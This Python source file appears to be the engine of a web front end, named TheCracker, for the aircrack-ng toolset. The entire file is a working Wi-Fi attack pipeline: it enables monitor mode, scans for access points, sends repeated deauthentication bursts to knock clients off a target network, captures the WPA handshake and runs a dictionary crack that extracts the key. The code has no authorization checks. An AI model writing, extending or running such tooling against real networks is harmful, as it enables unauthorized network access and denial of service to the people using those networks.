"""
Engine layer for TheCracker web UI.

Wraps the same airodump-ng / aireplay-ng / aircrack-ng workflow as the
original TheCracker.py CLI script, but replaces blocking subprocess.run()
calls (which inherit the terminal) with streamed subprocess output and an
event-callback system so a web frontend can render live progress.
"""

import csv
import io
import os
import re
import signal
import subprocess
import threading
import time

ANSI_ESCAPE = re.compile(r"(?:\x1B[@-_][0-?]*[ -/]*[@-~])")


def strip_ansi(text):
    return ANSI_ESCAPE.sub("", text)


class Engine:
    def __init__(self, interface="wlan0"):
        self.interface = interface
        self.monitor_interface = interface + "mon"

        self.scan_proc = None
        self.scan_thread = None
        self.scan_stop = threading.Event()
        self.scan_dir = None

        self.capture_proc = None
        self.capture_thread = None
        self.deauth_thread = None
        self.capture_stop = threading.Event()
        self.output_file = "handshake_capture"

        self.crack_proc = None
        self.crack_thread = None

        self._handlers = []

    # ---------- eventing ----------

    def on_event(self, callback):
        self._handlers.append(callback)

    def emit(self, event, data):
        for handler in self._handlers:
            try:
                handler(event, data)
            except Exception:
                pass

    def log(self, message, level="info"):
        self.emit("log", {"message": message, "level": level, "ts": time.time()})

    # ---------- status ----------

    def status(self):
        is_root = hasattr(os, "geteuid") and os.geteuid() == 0
        return {
            "interface": self.interface,
            "monitor_interface": self.monitor_interface,
            "is_root": is_root,
            "scanning": self.scan_proc is not None,
            "capturing": self.capture_proc is not None,
            "cracking": self.crack_proc is not None,
        }

    # ---------- monitor mode ----------

    def start_monitor_mode(self):
        self.log(f"Enabling monitor mode on {self.interface}...")
        subprocess.run(["airmon-ng", "start", self.interface], check=False)
        self.log(f"Monitor interface should now be {self.monitor_interface}")

    def stop_monitor_mode(self):
        self.log(f"Disabling monitor mode on {self.monitor_interface}...")
        subprocess.run(["airmon-ng", "stop", self.monitor_interface], check=False)

    # ---------- scanning ----------

    def start_scan(self, scan_dir="thecracker_scan"):
        if self.scan_proc:
            return
        self.scan_dir = scan_dir
        csv_path = f"{scan_dir}-01.csv"
        if os.path.exists(csv_path):
            os.remove(csv_path)

        self.scan_stop.clear()
        self.log("Starting network scan...")
        self.scan_proc = subprocess.Popen(
            ["airodump-ng", "--output-format", "csv", "-w", scan_dir, self.monitor_interface],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        self.scan_thread = threading.Thread(target=self._poll_scan_csv, daemon=True)
        self.scan_thread.start()

    def _poll_scan_csv(self):
        csv_path = f"{self.scan_dir}-01.csv"
        while not self.scan_stop.is_set():
            time.sleep(2)
            networks = self._parse_airodump_csv(csv_path)
            if networks is not None:
                self.emit("networks", networks)

    def _parse_airodump_csv(self, path):
        if not os.path.exists(path):
            return None
        try:
            with open(path, "r", encoding="utf-8", errors="replace") as f:
                content = f.read()
        except OSError:
            return None

        ap_section = content.split("\r\n\r\n")[0]
        rows = list(csv.reader(io.StringIO(ap_section)))
        if not rows:
            return []

        header = [h.strip() for h in rows[0]]
        networks = []
        for row in rows[1:]:
            if len(row) < len(header):
                continue
            rec = dict(zip(header, [c.strip() for c in row]))
            bssid = rec.get("BSSID")
            if not bssid or bssid == "BSSID":
                continue
            networks.append(
                {
                    "bssid": bssid,
                    "essid": rec.get("ESSID", ""),
                    "channel": rec.get("channel", ""),
                    "power": rec.get("Power", ""),
                    "privacy": rec.get("Privacy", ""),
                }
            )
        return networks

    def stop_scan(self):
        self.scan_stop.set()
        if self.scan_proc:
            self.scan_proc.send_signal(signal.SIGINT)
            try:
                self.scan_proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.scan_proc.terminate()
            self.scan_proc = None
        self.log("Scan stopped.")

    # ---------- capture + deauth ----------

    def start_capture(self, bssid, channel, duration=90, output_file="handshake_capture"):
        if self.capture_proc:
            return
        self.output_file = output_file
        self.capture_stop.clear()
        self.log(f"Starting {duration}s handshake capture on {bssid} (channel {channel})...")

        self.capture_proc = subprocess.Popen(
            ["airodump-ng", "-c", str(channel), "--bssid", bssid, "-w", output_file, self.monitor_interface],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        self.capture_thread = threading.Thread(target=self._read_capture_output, daemon=True)
        self.capture_thread.start()

        self.deauth_thread = threading.Thread(target=self._continuous_deauth, args=(bssid,), daemon=True)
        self.deauth_thread.start()

        threading.Thread(target=self._capture_timer, args=(duration,), daemon=True).start()

    def _read_capture_output(self):
        handshake_found = False
        for line in iter(self.capture_proc.stdout.readline, ""):
            clean = strip_ansi(line).strip()
            if not clean:
                continue
            if "WPA handshake" in clean and not handshake_found:
                handshake_found = True
                self.emit("handshake", {"info": clean})
                self.log("WPA handshake captured!", level="success")
            self.emit("capture_log", {"line": clean})

    def _continuous_deauth(self, bssid):
        while not self.capture_stop.is_set():
            self.log("Sending deauth burst to clients...")
            subprocess.run(
                ["aireplay-ng", "--deauth", "10", "-a", bssid, self.monitor_interface],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            self.capture_stop.wait(5)

    def _capture_timer(self, duration):
        start = time.time()
        while time.time() - start < duration and not self.capture_stop.is_set():
            self.emit("capture_progress", {"elapsed": time.time() - start, "duration": duration})
            time.sleep(1)
        self.stop_capture()

    def stop_capture(self):
        if self.capture_proc is None:
            return
        self.capture_stop.set()
        try:
            self.capture_proc.send_signal(signal.SIGINT)
            self.capture_proc.wait(timeout=5)
        except Exception:
            self.capture_proc.terminate()
        self.capture_proc = None
        self.log("Capture stopped.")
        self.emit("capture_done", {"output_file": self.output_file})

    # ---------- cracking ----------

    def start_crack(self, wordlist, bssid, output_file=None):
        if self.crack_proc:
            return
        output_file = output_file or self.output_file
        cap_file = f"{output_file}-01.cap"
        self.log(f"Starting dictionary crack against {cap_file}...")

        self.crack_proc = subprocess.Popen(
            ["aircrack-ng", "-w", wordlist, "-b", bssid, cap_file],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        self.crack_thread = threading.Thread(target=self._read_crack_output, daemon=True)
        self.crack_thread.start()

    def _read_crack_output(self):
        result = {"found": False, "key": None}
        for line in iter(self.crack_proc.stdout.readline, ""):
            clean = strip_ansi(line).strip()
            if not clean:
                continue
            self.emit("crack_log", {"line": clean})
            match = re.search(r"KEY FOUND!\s*\[\s*(.*?)\s*\]", clean)
            if match:
                result = {"found": True, "key": match.group(1)}

        self.crack_proc = None
        self.emit("crack_done", result)
        if result["found"]:
            self.log(f"Key found: {result['key']}", level="success")
        else:
            self.log("Key not found in wordlist.", level="warning")

    def stop_all(self):
        self.stop_scan()
        self.stop_capture()
        if self.crack_proc:
            self.crack_proc.terminate()
            self.crack_proc = None
